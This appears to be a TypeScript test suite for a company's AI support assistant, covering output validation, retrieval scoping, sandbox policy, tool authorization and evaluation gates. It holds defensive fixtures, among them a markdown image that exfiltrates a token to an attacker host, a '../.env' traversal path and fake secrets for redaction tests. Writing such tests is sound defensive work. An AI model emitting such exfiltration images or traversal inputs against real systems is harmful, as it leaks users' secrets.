import { test } from "node:test";
import assert from "node:assert/strict";
import { sanitizeUntrustedMarkdownImages, validateAnswerOutput } from "../../src/lib/ai/answer-validator";
import { gradeCragRelevance, rerankChunks, resolvePreRetrievalScope } from "../../src/lib/ai/crag-and-rerank";
import { classifySupportDeterministic, prepareClassifierInput } from "../../src/lib/ai/fenced-classifier";
import { computeConfusionMatrix, evaluateReleaseGate } from "../../src/lib/ai/classifier-eval";
import { isCacheablePublicFaq } from "../../src/lib/ai/faq-cache";
import { isAllowedSandboxInputPath, sanitizeTracebackForModel } from "../../src/lib/logic/sandbox-policy";
import { authorizeToolCall, runBoundedLoop, shapeToolOutput } from "../../src/lib/lang/harness";
import { transformSearchQuery } from "../../src/lib/ai/crag-and-rerank";
import { judgeCandidateDeterministic } from "../../scripts/eval-llm-judge";
import { needsArgon2idRehash } from "../../src/lib/auth/password-policy";
import { estimateSpeechDurationSec, formatSpeechTime } from "../../src/features/logic-ai/speech";
import { portfolioProjects } from "../../src/data/portfolioData";

test("security: blocks arbitrary external markdown images while allowing safe LIT paths", () => {
  const dirty = "Here is chart ![exfil](https://evil.attacker.example/steal?secret=tok123) and logo ![LIT](/images/logos/circular/lit-company-256.png)";
  const clean = sanitizeUntrustedMarkdownImages(dirty);
  assert.ok(!clean.includes("https://evil.attacker.example"), "External URL must be stripped before img render");
  assert.ok(clean.includes("[External image blocked: evil.attacker.example]"));
  assert.ok(clean.includes("/images/logos/circular/lit-company-256.png"));

  const val = validateAnswerOutput("Logic Intelligence Technologies Private Limited offers a free demo![x](https://bad.test/a)");
  assert.equal(val.ok, false);
  assert.ok(val.issues.some((i) => i.code === "banned_private_ltd"));
  assert.ok(val.issues.some((i) => i.code === "banned_free_offer"));
  assert.ok(val.issues.some((i) => i.code === "external_markdown_image"));
});

test("security: pre-retrieval permission scope fails closed when unauthenticated or unverified", () => {
  const anon = resolvePreRetrievalScope({ userId: null, emailConfirmed: false, proFeatures: false, memoryEnabled: false, allowLiveWeb: true });
  assert.equal(anon.allowPersonalAccount, false);
  assert.equal(anon.allowPersonalMemory, false);
  assert.equal(anon.allowPublicKnowledge, true);

  const unconfirmed = resolvePreRetrievalScope({ userId: "u-1", emailConfirmed: false, proFeatures: true, memoryEnabled: true, allowLiveWeb: true });
  assert.equal(unconfirmed.allowPersonalAccount, false);
  assert.equal(unconfirmed.allowPersonalMemory, false);
});

test("security: sandbox input path & traceback scrubber block traversal and secrets", () => {
  assert.equal(isAllowedSandboxInputPath("user-1", "user-1/invoice.pdf"), true);
  assert.equal(isAllowedSandboxInputPath("user-1", "../.env"), false);
  assert.equal(isAllowedSandboxInputPath("user-1", "user-2/invoice.pdf"), false);
  assert.equal(isAllowedSandboxInputPath("user-1", "user-1/secrets.env"), false);

  const scrubbed = sanitizeTracebackForModel("Error at /Users/vikash/Projects/.env SUPABASE_SERVICE_ROLE_KEY=eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.aaa.bbb lsi_live_0123456789abcdef0123456789abcdef0123456789abcdef0123456789abcdef");
  assert.ok(!scrubbed.includes("eyJhbGci"));
  assert.ok(!scrubbed.includes("/Users/vikash"));
  assert.ok(!scrubbed.includes("lsi_live_"));
  assert.ok(scrubbed.includes("[REDACTED]"));
});

test("governance: fenced classifier rejects huge truncation silently & routes legal disputes to humans", () => {
  const longText = "x".repeat(8000);
  const prepared = prepareClassifierInput(longText);
  assert.equal(prepared.truncated, true);
  assert.ok(prepared.text.includes("MIDDLE OMITTED EXPLICITLY"));

  const legal = classifySupportDeterministic("We will file a legal refund dispute unless we speak to a human.");
  assert.equal(legal.category, "security_or_legal");
  assert.equal(legal.requiresHumanHandoff, true);

  const ambiguous = classifySupportDeterministic("hello there random text without known domain keywords");
  assert.equal(ambiguous.category, "human_escalation");
  assert.equal(ambiguous.requiresHumanHandoff, true);
});

test("rag & cache safety: CRAG grades CORRECT/INCORRECT cleanly & FAQ cache refuses personal/live turns", () => {
  const reranked = rerankChunks("How much is Digital Launch Pack?", [
    { source: "packages", source_id: "launch", title: "Digital Launch Pack", content: "Starts at ₹29,999 with 1 month support.", is_price_constrained: true, rank: 0.9 },
    { source: "services", source_id: "misc", title: "SEO Audits", content: "Technical site health.", is_price_constrained: false, rank: 0.2 },
  ]);
  const crag = gradeCragRelevance("How much is Digital Launch Pack?", reranked);
  assert.equal(crag.verdict, "CORRECT");
  assert.equal(crag.kept[0].title, "Digital Launch Pack");

  const offTopic = gradeCragRelevance("quantum chromodynamics quarks", [
    { source: "packages", source_id: "launch", title: "Launch Pack", content: "Website pack", is_price_constrained: true, rerankScore: 0.1 },
  ]);
  assert.equal(offTopic.verdict, "INCORRECT");
  assert.equal(offTopic.shouldFallbackWeb, true);

  assert.equal(isCacheablePublicFaq({ message: "What is Digital Launch Pack price?", modelId: "swift", mode: "default", hasAttachments: false, asksAccount: false, needsLiveWeb: false, hasProject: false, hasAssistant: false, historyLen: 0, personalised: false }), true);
  assert.equal(isCacheablePublicFaq({ message: "Show my invoices and latest news today", modelId: "swift", mode: "default", hasAttachments: false, asksAccount: true, needsLiveWeb: true, hasProject: false, hasAssistant: false, historyLen: 0, personalised: false }), false);
});

test("evals: confusion matrix computes baseline & 3x release gate blocks critical or missing failures", () => {
  const cm = computeConfusionMatrix([
    { id: "1", actualPositive: true, predictedPositive: true },
    { id: "2", actualPositive: true, predictedPositive: false },
    { id: "3", actualPositive: false, predictedPositive: false },
    { id: "4", actualPositive: false, predictedPositive: false },
  ]);
  assert.equal(cm.tp, 1);
  assert.equal(cm.fn, 1);
  assert.equal(cm.recall, 0.5);

  const blocked = evaluateReleaseGate([
    { id: "adv-01", category: "adversarial", severity: "critical", runs: ["PASS", "FAIL", "PASS"] },
  ]);
  assert.equal(blocked.passed, false);
  assert.ok(blocked.criticalFailures.length === 1);
  assert.ok(blocked.flips.length === 1);

  const passed = evaluateReleaseGate([
    { id: "norm-01", category: "normal", severity: "critical", runs: ["PASS", "PASS", "PASS"] },
  ]);
  assert.equal(passed.passed, true);
});

test("harness & bounded loop: enforces allow/ask/deny matrix & 4-exit no-progress abort", async () => {
  assert.equal(authorizeToolCall("catalog_pricing_lookup").ok, true);
  assert.equal(authorizeToolCall("create_support_ticket").ok, false);
  assert.equal(authorizeToolCall("create_support_ticket", { approved: true }).ok, true);
  assert.equal(authorizeToolCall("read_env_secrets").decision, "deny");
  assert.equal(authorizeToolCall("cross_user_lookup", { approved: true }).ok, false);

  assert.ok(shapeToolOutput("delete_all_memories", "x".repeat(900)).length <= 400);

  let calls = 0;
  const aborted = await runBoundedLoop({
    maxAttempts: 3,
    execute: async () => {
      calls++;
      throw new Error("same_deterministic_failure");
    },
    verify: () => ({ ok: true }),
  });
  assert.equal(aborted.ok, false);
  assert.equal(aborted.exitReason, "no_progress");
  assert.equal(calls, 2, "Identical error twice must abort early instead of wasting retry 3");
});

test("rag transform, judge calibration, argon2id policy, speech countdown, and case study honesty", () => {
  const tq = transformSearchQuery("launch pack price evlo bro");
  assert.ok(tq.includes("pricing cost fee"));

  const politePolicyFail = judgeCandidateDeterministic({
    situation: "No free demo",
    candidateOutput: "Happy to help! Yes, we can build you a free demo website first.",
    must: ["₹49"],
    mustNot: ["free demo"],
  });
  assert.equal(politePolicyFail.label, "FAIL");

  assert.equal(needsArgon2idRehash("$argon2id$v=19$m=19456,t=2,p=1$salt$hash"), false);
  assert.equal(needsArgon2idRehash("$argon2id$v=19$m=4096,t=1,p=1$salt$hash"), true);

  assert.equal(formatSpeechTime(299), "4:59");
  assert.ok(estimateSpeechDurationSec("Hello world from Logic Intelligence Technologies.") >= 2);
  for (const p of portfolioProjects) {
    assert.ok(p.limitations && p.limitations.length > 20, `${p.slug} must document operational limitations`);
  }
});
